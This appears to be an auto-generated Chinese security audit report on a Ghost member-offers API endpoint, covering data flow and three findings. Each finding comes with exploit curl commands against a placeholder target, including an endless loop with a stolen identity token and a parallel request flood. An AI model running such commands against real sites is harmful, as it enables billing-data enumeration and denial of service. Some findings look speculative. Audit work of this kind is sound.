# 接口审计报告

## 1. 审计入口
- 审计函数：`routerController.getMemberOffers`
- 路由/URL：`POST /members/api/member/offers`
- 文件位置：
  - [ghost/core/core/server/web/members/app.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/members/app.js):61
  - [ghost/core/core/server/services/members/members-api/controllers/router-controller.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/members-api/controllers/router-controller.js):950
- 认证要求：请求体中的 `identity` token

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `identity` | JSON body | string | 是 | 成员 identity token |
| 请求体 | `redemption_type` | JSON body | string | 是 | 仅允许 `retention` |
| 成员状态 | stripe subscriptions / price / product | repository | relation | 否 | 决定是否返回 offers |

## 3. 数据流分析

1. 路由使用 `bodyParser.json()`。
2. `getMemberOffers()` 要求 `identity` 存在，并解码出成员邮箱。
3. 通过 `memberRepository.get({email}, {withRelated:[...]})` 拉取订阅、价格和产品关系。
4. 只允许 `redemption_type='retention'`。
5. 根据订阅状态逐层筛选：
   - 无活跃订阅 -> 空数组
   - 多活跃订阅 -> 空数组
   - `cancel_at_period_end` -> 空数组
   - 已有 `offer_id` -> 空数组
   - 试用期内 -> 空数组
   - 缺少 stripe product/product -> 空数组
6. 通过 `offersAPI.listOffersAvailableToSubscription(...)` 获取可用 retention offers，返回 `{offers}`。

## 4. 漏洞列表

### 漏洞 1: 可基于响应差异枚举成员订阅状态和 retention 条件
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  接口对“无 token/无 member/无活跃订阅/多订阅/已取消/已有 offer/试用中”等状态返回不同的 HTTP 状态或空数组。拿到 identity 后，攻击者可以精细推断该成员当前账单生命周期。
- 漏洞触发数据流：
  `identity` -> `decodeToken()` -> 订阅关系查询 -> 多个条件分支 -> 401/404/200空数组/200 offers。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/member/offers HTTP/1.1
  Content-Type: application/json

  {"identity":"MEMBER_IDENTITY","redemption_type":"retention"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -i 'https://target/members/api/member/offers' \
    -H 'Content-Type: application/json' \
    --data '{"identity":"MEMBER_IDENTITY","redemption_type":"retention"}'
  ```
- 影响：
  会泄露成员是否已付费、是否已在取消流程中、是否已使用 offer 等账单情报。

### 漏洞 2: `identity` bearer token 一旦泄露，可被用来批量探测商业优惠配置
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  接口不依赖当前 session，而依赖 body token。被盗 token 可被外部脚本反复调用，以探测站点 retention offer 策略和目标成员可见的优惠组合。
- 漏洞触发数据流：
  `identity` -> member/subscription lookup -> `offersAPI.listOffersAvailableToSubscription()`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/member/offers
  {"identity":"STOLEN_IDENTITY"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  while true; do
    curl -s 'https://target/members/api/member/offers' \
      -H 'Content-Type: application/json' \
      --data '{"identity":"STOLEN_IDENTITY"}';
  done
  ```
- 影响：
  使优惠和账单状态暴露给非 session 上下文中的攻击者。

### 漏洞 3: 高频调用会拉取多层订阅关系和 offers 服务，存在外部依赖放大型 DoS 面
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  单次请求需要查询 member 及多层 related models，并可能调用 offers API。缺少显式速率限制时，可被有效 token 重放放大成本。
- 漏洞触发数据流：
  高频请求 -> DB related fetch -> `offersAPI.listOffersAvailableToSubscription()`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/member/offers
  {"identity":"MEMBER_IDENTITY"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  seq 1 100 | xargs -I{} -P 20 curl -s 'https://target/members/api/member/offers' \
    -H 'Content-Type: application/json' \
    --data '{"identity":"MEMBER_IDENTITY"}' >/dev/null
  ```

## 5. 待验证点
- 需要继续检查 `offersAPI.listOffersAvailableToSubscription()` 是否会暴露额外价格或折扣细节。
- 需要确认 identity token 生命周期和刷新策略。

## 6. 结论
该接口的主要问题不在直接越权，而在于它是一个高价值的账单情报枚举点。拿到成员 identity 后，可以相对稳定地探测订阅状态和 retention 策略。
